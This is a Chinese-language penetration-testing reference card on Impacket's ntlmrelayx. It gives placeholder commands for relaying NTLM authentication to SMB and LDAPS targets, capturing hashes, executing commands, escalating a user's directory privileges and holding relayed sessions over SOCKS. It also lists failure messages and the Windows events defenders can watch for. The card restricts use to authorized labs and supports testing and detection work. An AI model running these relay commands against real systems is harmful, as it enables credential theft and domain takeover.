# ntlmrelayx 用法（R-IDN-09）

- 服务：NTLM 认证中继（SMB、LDAP/LDAPS、HTTP、MSSQL、RPC 等目标协议） ｜ 端口：入站 445/139/80/8080，出站 445/389/636/1433/80 ｜ 动作：建立中继监听、按目标列表转发认证、导出哈希/执行授权命令、启动 SOCKS 会话 ｜ 工具：`impacket-ntlmrelayx`、`Responder`（触发认证） ｜ 适用系统与版本：Kali GNU/Linux Rolling（Impacket 0.13.1） ｜ 前提：仅限明确授权的 AD 靶场；目标未启用 SMB 签名、LDAP 签名/通道绑定允许中继；已配置触发源与目标列表；中继成功不等于提权或接管 ｜ 占位符：`<TARGETS_FILE>`、`<TARGET_IP>`、`<COMMAND>`、`<HASH_FILE>`、`<LOOT_DIR>`、`<DC_IP>`、`<TARGET_USER>`、`<SOCKS_PORT>` ｜ 证据状态：文档核对

## 建立中继与捕获哈希

`impacket-ntlmrelayx -tf <TARGETS_FILE> -smb2support -of <HASH_FILE> -l <LOOT_DIR>`
条件：已准备仅包含授权目标的 `<TARGETS_FILE>`，并确认目标 SMB 签名未强制要求时使用。
作用：从目标列表读取中继目标，以 SMB2 支持接收中继连接，将捕获的哈希写入 `<HASH_FILE>` 相关文件并把 loot 保存到 `<LOOT_DIR>`；目标列表每行一个主机或完整 URL。

`impacket-ntlmrelayx -t smb://<TARGET_IP> -smb2support -c <COMMAND>`
条件：明确授权在目标上执行验证命令，且目标允许匿名/中继管理员权限时使用。
作用：将认证中继到单个 SMB 目标并执行 `<COMMAND>` 以验证中继影响；先在实验账户和一次性靶机验证，不要对生产主机执行。

`impacket-ntlmrelayx -t ldaps://<DC_IP> --escalate-user <TARGET_USER>`
条件：已确认目标 LDAP/LDAPS 未强制签名或通道绑定，且授权测试 LDAP 中继提权路径时使用。
作用：向 `<DC_IP>` 的 LDAPS 中继认证，并尝试提升 `<TARGET_USER>` 的目录权限；若签名/通道绑定强制生效，会提前失败且不应绕过限制。

## SOCKS、交互与监听控制

`impacket-ntlmrelayx -tf <TARGETS_FILE> -socks -socks-port <SOCKS_PORT>`
条件：需要观察已中继的认证会话并复用经过认证的 SOCKS 连接时使用。
作用：启动 SOCKS 代理监听 `<SOCKS_PORT>`，成功中继的连接保留为可用会话；实际工具只能连接已成功中继的协议会话，不代表任意目标端口均可访问。

`impacket-ntlmrelayx -tf <TARGETS_FILE> -i`
条件：希望在中继成功后交互式查看 SMB/LDAP/SQL 会话时使用。
作用：开启本地交互式控制台；中继类型决定可用的交互命令，不能把所有协议都当成 shell。

`impacket-ntlmrelayx -t smb://<TARGET_IP> --no-http-server --no-smb-server`
条件：只测试特定协议目标、需要关闭多余中继监听服务以减少暴露面时使用。
作用：关闭 HTTP 与 SMB 内建监听，只保留显式目标所需的出站中继；实际开关应按帮助列表选择，避免误关闭接收伪造认证所需的服务器。

## 预期输出与失败分支

- `SMB signing is required on target` 或中继后认证失败：目标强制 SMB 签名，LanmanServer 默认策略不允许中继；这是目标防护生效，不是命令错误。
- LDAP 中继报 `LDAP signing is required`、`channel binding` 或权限错误：确认目标 LDAP 签名/通道绑定与账号权限；不要将失败解释为目录可被接管。
- 启动时报端口占用：默认 445/139/80 已被 Responder 或系统服务占用；关闭冲突服务或使用 `--no-smb-server` 等选项，但保持触发认证所需的监听链路。
- 目标列表无连接：检查 `<TARGETS_FILE>` 的 URL 格式、DNS/端口、网络可达性和触发源是否发送认证；先看 `-debug` 输出。
- 中继成功但没有命令执行或哈希导出：中继账号可能不是目标本地管理员，或目标协议不允许该操作；应以具体输出和权限模型判断影响。

## 对应检测观测

- 目标端：4624/4625 登录事件中的异常源 IP、登录类型与账号组合；SMB 会话和共享访问日志；LDAP 写入/ACL 修改与 5136 事件。
- 域控：LDAP 签名/通道绑定检查、中继来源的 LDAP 绑定失败、`--escalate-user` 引起的权限变化；4662/5136 关联。
- 网络侧：短时间内同一源 IP 向多个目标发起的 SMB/LDAP 认证、异常 SMB2 协商、Responder 触发后的 NTLM 认证流。
- 终端：可疑命令执行、服务/计划任务创建、进程链与 PowerShell 日志；SOCKS/交互会话只应出现在授权靶场。

## 来源与许可

- Impacket 0.13.1 的 `ntlmrelayx.py -h` 输出与公开使用说明；NTLM 中继前提参考 Microsoft 的 SMB 签名、LDAP 签名与 LDAP 通道绑定文档；Impacket 许可按上游仓库执行。本文仅限授权靶场使用。
